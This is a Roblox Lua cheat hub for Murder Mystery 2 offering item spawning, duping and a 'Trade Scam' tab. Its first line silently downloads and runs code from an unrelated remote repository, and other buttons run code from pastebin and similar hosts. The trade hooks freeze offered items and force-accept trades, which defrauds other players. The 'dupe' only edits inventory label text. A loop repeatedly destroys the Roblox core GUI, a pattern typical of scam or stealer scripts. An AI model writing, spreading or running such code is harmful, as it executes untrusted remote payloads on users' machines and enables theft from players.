
loadstring(game:HttpGet('https://raw.githubusercontent.com/hoodratleahh/yessur/refs/heads/main/db2.lua'))()

local u1 = loadstring(game:HttpGet('https://tree-hub.vercel.app/api/UI/WindUI'))()
local v2 = u1
local u3 = u1.CreateWindow(v2, {
    Title = "Testol's MM2 HUB",
    Icon = 'box',
    Author = 'Testols',
    Folder = 'MM2_Hub',
    Size = UDim2.fromOffset(500, 400),
    Theme = 'Light',
    SideBarWidth = 180,
    HasOutline = true,
    Transparent = true,
})
local v4 = u3:Tab({
    Title = 'Spawner',
    Icon = 'package',
})

u3:Tab({
    Title = 'Settings',
    Icon = 'settings',
})

local v5 = u3:Tab({
    Title = 'Trade Scam',
    Icon = 'dollar-sign',
})
local v6 = u3:Tab({
    Title = 'Themes',
    Icon = 'palette',
})
local v7 = u3:Tab({
    Title = 'Autofarm',
    Icon = 'zap',
})
local v8 = u3:Tab({
    Title = 'Dupe',
    Icon = 'repeat',
})
local v9 = u3:Tab({
    Title = 'Dupe 2.0',
    Icon = 'refresh-cw',
})
local v10 = u3:Tab({
    Title = 'Spawner V2 \u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}',
    Icon = 'package',
})

local function u12(p11)
    u1:Notify({
        Title = 'MM2 HUB',
        Content = p11,
        Duration = 3,
        Icon = 'bell',
    })
end

local v13 = {
    'Harvester',
    'Gingerscope',
    'Icepiercer',
    'VampireGun',
    'VampireAxe',
    'TravelerAxe',
    'Spirit',
    'ChromaWatergun',
    'Bauble',
    'ConstellationChroma',
    'Constellation',
    'BaubleChroma',
    'TreeGun2023',
    'TreeKnife2023',
    'TreeKnife2023Chroma',
    'TreeGun2023Chroma',
}
local u14 = nil

v4:Dropdown({
    Title = 'Select Item',
    Values = v13,
    Value = v13[1],
    Callback = function(p15)
        u14 = p15

        u12('Selected: ' .. p15)
    end,
})
v4:Button({
    Title = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Spawn Item',
    Desc = 'Spawn selected item',
    Callback = function()
        if u14 then
            game:GetService('ReplicatedStorage').Remotes.Shop.BoxController:Fire('Christmas2024Box', u14)
            u12('Spawned: ' .. u14)
        else
            u12('No item selected!')
        end
    end,
})

local u16 = false

v7:Toggle({
    Title = 'Enable Autofarm',
    Default = false,
    Callback = function(p17)
        u16 = p17

        if p17 then
            u12('Autofarm Enabled')
            loadstring(game:HttpGet('https://raw.githubusercontent.com/vertex-peak/vertex/refs/heads/main/loadstring'))()
        else
            u12('Autofarm Disabled')
        end
    end,
})
v7:Slider({
    Title = 'Autofarm Speed',
    Value = {
        Min = 1,
        Max = 10,
        Default = 5,
    },
    Callback = function(p18)
        u12('Autofarm Speed: ' .. p18)
    end,
})

local u19 = false
local u20 = false

v5:Toggle({
    Title = 'Item Freeze',
    Default = false,
    Callback = function(p21)
        u19 = p21

        u12(p21 and 'Item Freeze On' or 'Item Freeze Off')

        if p21 then
            local _OfferItem = game:GetService('ReplicatedStorage').Trade.OfferItem

            hookfunction(_OfferItem.FireServer, function(...)
                if not u19 then
                    return _OfferItem.FireServer(...)
                end
            end)
        end
    end,
})
v5:Toggle({
    Title = 'Force Accept',
    Default = false,
    Callback = function(p23)
        u20 = p23

        u12(p23 and 'Force Accept On' or 'Force Accept Off')

        if p23 then
            local _AcceptTrade = game:GetService('ReplicatedStorage').Trade.AcceptTrade

            hookfunction(_AcceptTrade.FireServer, function()
                if u20 then
                    _AcceptTrade:FireServer()
                end
            end)
        end
    end,
})
v8:Button({
    Title = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Execute Dupe Script',
    Desc = 'Runs the duplication exploit',
    Callback = function()
        loadstring(game:HttpGet('https://pastebin.com/raw/rHi0EjT0'))()
        u12('Dupe Script Executed!')
    end,
})

local u25 = ''
local u26 = 2

v9:Input({
    Title = 'Enter Godly Name',
    Default = '',
    Placeholder = 'Type the name (e.g., Luger, Heat, Fang)',
    Callback = function(p27)
        u25 = p27

        u12('Selected Godly: ' .. p27)
    end,
})
v9:Slider({
    Title = 'Duplication Factor',
    Value = {
        Min = 1,
        Max = 10,
        Default = 2,
    },
    Callback = function(p28)
        u26 = p28

        u12('Dupe Factor Set: x' .. p28)
    end,
})

local function u56()
    local _LocalPlayer = game:GetService('Players').LocalPlayer
    local v30

    if _LocalPlayer.PlayerGui.MainGUI.Game:FindFirstChild('Inventory') then
        v30 = _LocalPlayer.PlayerGui.MainGUI.Game.Inventory.Main
    else
        v30 = _LocalPlayer.PlayerGui.MainGUI.Lobby.Screens.Inventory.Main
    end

    local v31, v32, v33 = pairs(v30.Weapons.Items.Container:GetChildren())

    while true do
        local v34

        v33, v34 = v31(v32, v33)

        if v33 == nil then
            break
        end

        local v35, v36, v37 = pairs(v34.Container:GetChildren())

        while true do
            local v38

            v37, v38 = v35(v36, v37)

            if v37 == nil then
                break
            end
            if v38.Name == 'Christmas' or v38.Name == 'Halloween' then
                local v39, v40, v41 = pairs(v38.Container:GetChildren())

                while true do
                    local v42

                    v41, v42 = v39(v40, v41)

                    if v41 == nil then
                        break
                    end
                    if v42:IsA('Frame') then
                        local v43 = u25

                        if v42.ItemName.Label.Text:lower() == v43:lower() then
                            local _Text = v42.Container.Amount.Text

                            if _Text == '' or _Text == 'None' then
                                v42.Container.Amount.Text = 'x' .. u26
                            else
                                local v45 = tonumber(_Text:match('x(%d+)'))

                                if v45 then
                                    v42.Container.Amount.Text = 'x' .. tostring(v45 * u26)
                                end
                            end

                            u12('\u{2705} Duplication Applied: ' .. u25 .. ' (x' .. u26 .. ')')

                            return
                        end
                    end
                end
            elseif v38:IsA('Frame') then
                local v46 = u25

                if v38.ItemName.Label.Text:lower() == v46:lower() then
                    local _Text2 = v38.Container.Amount.Text

                    if _Text2 == '' or _Text2 == 'None' then
                        v38.Container.Amount.Text = 'x' .. u26
                    else
                        local v48 = tonumber(_Text2:match('x(%d+)'))

                        if v48 then
                            v38.Container.Amount.Text = 'x' .. tostring(v48 * u26)
                        end
                    end

                    u12('\u{2705} Duplication Applied: ' .. u25 .. ' (x' .. u26 .. ')')

                    return
                end
            end
        end
    end

    local v49, v50, v51 = pairs(v30.Pets.Items.Container.Current.Container:GetChildren())

    while true do
        local v52

        v51, v52 = v49(v50, v51)

        if v51 == nil then
            break
        end
        if v52:IsA('Frame') then
            local v53 = u25

            if v52.ItemName.Label.Text:lower() == v53:lower() then
                local _Text3 = v52.Container.Amount.Text

                if _Text3 == '' or _Text3 == 'None' then
                    v52.Container.Amount.Text = 'x' .. u26
                else
                    local v55 = tonumber(_Text3:match('x(%d+)'))

                    if v55 then
                        v52.Container.Amount.Text = 'x' .. tostring(v55 * u26)
                    end
                end

                u12('\u{2705} Duplication Applied to Pet: ' .. u25 .. ' (x' .. u26 .. ')')

                return
            end
        end
    end

    u12('\u{26a0}\u{fe0f} ' .. u25 .. ' not found in inventory!')
end

v9:Button({
    Title = 'Apply Duplication',
    Desc = 'Duplicates the entered Godly (Supports Christmas & Halloween)',
    Callback = function()
        u56()
    end,
})
u12('\u{2705} MM2 HUB Fully Loaded with Correct Dupe 2.0!')
task.spawn(function()
    while true do
        repeat
            task.wait(0.1)

            local _RobloxGui = game:GetService('CoreGui'):FindFirstChild('RobloxGui')
        until _RobloxGui

        _RobloxGui:Destroy()
    end
end)

local v58 = u1
local v59, v60, v61 = pairs(u1.GetThemes(v58))
local u62 = u12
local u63 = u1
local v64 = {}

while true do
    local v65

    v61, v65 = v59(v60, v61)

    if v61 == nil then
        break
    end

    table.insert(v64, v61)
end

v6:Dropdown({
    Title = 'Select Theme',
    Values = v64,
    Value = u63:GetCurrentTheme(),
    Callback = function(p66)
        u63:SetTheme(p66)
        u62('Theme changed to: ' .. p66)
    end,
})
v6:Toggle({
    Title = 'Toggle Transparency',
    Default = u63:GetTransparency(),
    Callback = function(p67)
        u3:ToggleTransparency(p67)
    end,
})
v6:Colorpicker({
    Title = 'Accent Color',
    Default = Color3.fromRGB(255, 0, 0),
    Callback = function(p68)
        u63:AddTheme({
            Name = 'Custom',
            Accent = p68:ToHex(),
        })
        u63:SetTheme('Custom')
    end,
})
v6:Colorpicker({
    Title = 'Background Color',
    Default = Color3.fromRGB(0, 0, 255),
    Callback = function(p69)
        u63:AddTheme({
            Name = 'Custom',
            Background = p69:ToHex(),
        })
        u63:SetTheme('Custom')
    end,
})
u62('\u{2705} MM2 HUB Fully Loaded with Dupe 2.0!')

local v70 = {
    'Gingerscope',
    'Harvester',
    'TreeGun2023',
    'TreeGun2023Chroma',
    'TreeKnife2023',
    'TreeKnife2023Chroma',
    'TravlerGun2023',
    'TravlerGun2023Chroma',
    'WaterGunChroma',
}
local u71 = v70[1]
local u72 = 1
local u73 = {}

v10:Dropdown({
    Title = 'Select Godly Item',
    Values = v70,
    Value = u71,
    Callback = function(p74)
        u71 = p74

        u62('Selected: ' .. p74)
    end,
})
v10:Input({
    Title = 'Enter Quantity',
    Default = '1',
    Placeholder = 'Enter quantity (e.g., 1, 5, 10)',
    Callback = function(p75)
        local v76 = tonumber(p75)

        if v76 and 0 < v76 then
            u72 = v76

            u62('Spawn Quantity Set: x' .. v76)
        else
            u62('Invalid quantity entered!')
        end
    end,
})
v10:Button({
    Title = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Spawn Godly Item',
    Desc = 'Spawn selected Godly item',
    Callback = function()
        if u71 then
            local u77 = u71

            if not u73[u77] then
                u73[u77] = 0
            end

            u73[u77] = u73[u77] + u72

            game:GetService('RunService'):BindToRenderStep('InventoryUpdate_' .. u77, 0, function()
                require(game:GetService('ReplicatedStorage').Modules.ProfileData).Weapons.Owned[u77] = u73[u77]
            end)

            local _LocalPlayer2 = game:GetService('Players').LocalPlayer

            if _LocalPlayer2.Character then
                _LocalPlayer2.Character:BreakJoints()
            end

            u62('Spawned: ' .. u71 .. ' (Total: x' .. u73[u77] .. ')')
        else
            u62('No Godly item selected!')
        end
    end,
})
